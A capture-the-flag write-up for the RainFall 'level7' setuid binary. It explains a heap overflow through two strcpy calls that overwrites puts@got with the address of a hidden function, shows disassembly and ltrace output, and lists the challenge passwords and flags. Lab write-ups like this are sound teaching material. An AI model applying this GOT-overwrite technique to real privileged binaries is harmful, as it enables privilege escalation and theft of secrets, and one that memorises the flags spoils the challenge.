# level7

| | |
| --- | --- |
| login | `level7` / `f73dcb7a06f60e3ccc608990b0a046359d42a1a0489ffeefd0d9cb2d7c9cb82d` (level6's flag) |
| next pass (level8) | `5684af5cb4c8679958be4abe6373147ab52d95768e047820bf382e44fa8d8fb9` |

Setuid binary owned by level8. Bare it segfaults (wants `argv[1]` and `argv[2]`). No format
string, no echo. Just read it.

`main` builds two little structs on the heap, each `{ int i; char *buf; }`, then copies our two
arguments into their buffers with no bounds check (see `source`):

```
80485a0:  call strcpy      ; strcpy(a->buf, argv[1])
80485bd:  call strcpy      ; strcpy(b->buf, argv[2])
80485d3:  call fopen       ; "/home/user/level8/.pass", "r"
80485eb:  call fgets       ; read the file into a global (0x8049960)
80485f7:  call puts        ; puts("~~")
```

Two things stand out. It opens level8's `.pass` and `fgets` it into a global buffer, so the
secret is sitting in memory the whole time. And there's an uncalled function `m()`:

```
080484f4 <m>:
 804851a:  call printf     ; printf("%s - %d\n", global, time(0))
```

`m()` prints that exact global. So if I get `m()` to run, it reads me the pass. I need to hijack
a call, and `main`'s last act is `puts("~~")`.

`a->buf` and `b->buf` are both 8-byte heap chunks, and `b`'s struct sits just past `a->buf`.
Overflowing the first `strcpy` runs into `b->buf`, the pointer the second `strcpy` writes
through.

Why 20 bytes to reach it? `main` makes four `malloc(8)` calls, and `ltrace` shows where they
land:

```bash
level7@RainFall:~$ ltrace ./level7 AAAA BBBB 2>&1 | grep -E 'malloc|strcpy'
malloc(8) = 0x0804a008        <- a (struct {int i; char *buf})
malloc(8) = 0x0804a018        <- a->buf   (strcpy of argv[1] lands here)
malloc(8) = 0x0804a028        <- b
malloc(8) = 0x0804a038        <- b->buf   (strcpy of argv[2])
strcpy(0x0804a018, "AAAA")
strcpy(0x0804a038, "BBBB")
```

Chunks are 16 bytes apart. The first `strcpy` writes from `a->buf` at `0x0804a018`, and `b`'s
`buf` pointer sits at `b + 4 = 0x0804a02c`. `0x0804a02c - 0x0804a018 = 0x14` = 20 bytes of filler
to reach it. So:

- `argv[1]` = 20 bytes of filler + `puts@got` (`0x08049928`). Now `b->buf` points at the GOT
  entry for `puts`.
- `argv[2]` = `m()`'s address (`0x080484f4`). The second `strcpy` writes it into `puts@got`.

`puts@got` now holds `m`. When `main` calls `puts("~~")` it calls `m()` instead, which prints the
global that `fgets` already filled with level8's password:

```bash
level7@RainFall:~$ sh /tmp/l7_exploit.sh
5684af5cb4c8679958be4abe6373147ab52d95768e047820bf382e44fa8d8fb9
 - 1791403192
```

The `- <number>` tail is just the `time(0)` from `m`'s `"%s - %d"`; the hash is the pass. I know
that number is sitting RIGHT THERE looking like the second half of something. It isn't. I typed it
into the login prompt anyway. Don't be me.
